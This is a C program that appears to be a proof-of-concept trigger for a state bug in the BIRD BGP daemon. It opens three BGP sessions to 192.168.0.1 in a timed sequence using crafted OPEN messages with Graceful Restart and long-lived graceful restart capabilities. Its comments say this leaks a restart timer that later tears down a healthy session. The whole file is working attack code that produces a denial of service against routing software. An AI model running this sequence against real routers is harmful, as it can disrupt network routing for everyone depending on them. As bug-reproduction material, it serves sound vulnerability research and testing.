#include <arpa/inet.h>
#include <stdint.h>
#include <stdio.h>
#include <string.h>
#include <sys/socket.h>
#include <unistd.h>

static void write_all(int fd, const uint8_t *buf, size_t len) {
  size_t off = 0;
  while (off < len) {
    ssize_t n = write(fd, buf + off, len - off);
    if (n <= 0) break;
    off += (size_t)n;
  }
}

static int connect_bird(void) {
  int fd = socket(AF_INET, SOCK_STREAM, 0);
  if (fd < 0) return -1;
  struct sockaddr_in dst = {};
  dst.sin_family = AF_INET;
  dst.sin_port = htons(179);
  inet_pton(AF_INET, "192.168.0.1", &dst.sin_addr);
  while (connect(fd, (struct sockaddr *)&dst, sizeof(dst)) < 0) {
    usleep(100000);
  }
  return fd;
}

static void send_open(int fd, uint16_t gr_time, int gr_fwd, uint32_t llgr_time, int llgr_fwd, int with_llgr) {
  uint8_t caps[64];
  size_t clen = 0;
  // Cap 1: MP-BGP IPv4 Unicast
  uint8_t mp[6] = {1, 4, 0, 1, 0, 1};
  memcpy(caps + clen, mp, 6); clen += 6;
  // Cap 64: Graceful Restart
  uint16_t gr_hdr = (uint16_t)((gr_fwd ? 0x8000 : 0) | (gr_time & 0x0fff));
  uint8_t gr[8] = {64, 6, (uint8_t)(gr_hdr >> 8), (uint8_t)(gr_hdr & 0xff),
                   0, 1, 1, (uint8_t)(gr_fwd ? 0x80 : 0)};
  memcpy(caps + clen, gr, 8); clen += 8;
  // Cap 71: LLGR
  if (with_llgr) {
    uint8_t llgr[9] = {71, 7, 0, 1, 1, (uint8_t)(llgr_fwd ? 0x80 : 0),
                       (uint8_t)((llgr_time >> 16) & 0xff),
                       (uint8_t)((llgr_time >> 8) & 0xff),
                       (uint8_t)(llgr_time & 0xff)};
    memcpy(caps + clen, llgr, 9); clen += 9;
  }

  uint8_t pkt[128];
  memset(pkt, 0xff, 16);
  uint16_t plen = (uint16_t)(29 + 2 + clen);
  pkt[16] = (uint8_t)(plen >> 8); pkt[17] = (uint8_t)(plen & 0xff);
  pkt[18] = 1; // OPEN
  pkt[19] = 4; // ver
  pkt[20] = (65002 >> 8) & 0xff; pkt[21] = 65002 & 0xff;
  pkt[22] = 0; pkt[23] = 30;
  pkt[24] = 2; pkt[25] = 2; pkt[26] = 2; pkt[27] = 2;
  pkt[28] = (uint8_t)(2 + clen);
  pkt[29] = 2; // Option 2: Capabilities
  pkt[30] = (uint8_t)clen;
  memcpy(pkt + 31, caps, clen);
  write_all(fd, pkt, plen);
}

static void send_keepalive(int fd) {
  uint8_t ka[19];
  memset(ka, 0xff, 16);
  ka[16] = 0; ka[17] = 19; ka[18] = 4;
  write_all(fd, ka, sizeof(ka));
}

int main(void) {
  uint8_t buf[512];

  // Session 1: GR(4s) + LLGR(2s)
  int s1 = connect_bird();
  if (s1 < 0) return 1;
  (void)read(s1, buf, sizeof(buf));
  send_open(s1, 4, 0, 2, 0, 1);
  (void)read(s1, buf, sizeof(buf));
  send_keepalive(s1);
  usleep(200000);
  // Crash #1
  close(s1);

  // Wait 4.5s for GR(4s) timeout -> LLGR stale_timer(2s) starts
  usleep(4500000);

  // Session 2: Reconnect mid-LLGR (forwarding preserved), Crash #2 before EoR
  int s2 = connect_bird();
  if (s2 < 0) return 1;
  (void)read(s2, buf, sizeof(buf));
  send_open(s2, 4, 1, 2, 1, 1);
  (void)read(s2, buf, sizeof(buf));
  send_keepalive(s2);
  usleep(200000);
  // Crash #2 before EoR -> re-arms gr_timer(4s) while stale_timer(~1.3s left) keeps ticking!
  close(s2);

  // Wait 2.0s for LLGR stale_timer to expire (gr_active_num->0, p->gr_timer LEAKED!)
  usleep(2000000);

  // Session 3: Establish healthy session (GR-only, no LLGR)
  int s3 = connect_bird();
  if (s3 < 0) return 1;
  (void)read(s3, buf, sizeof(buf));
  send_open(s3, 4, 0, 0, 0, 0);
  (void)read(s3, buf, sizeof(buf));
  send_keepalive(s3);

  // Wait for leaked p->gr_timer to fire and kill healthy Session 3!
  usleep(3000000);
  close(s3);
  return 0;
}
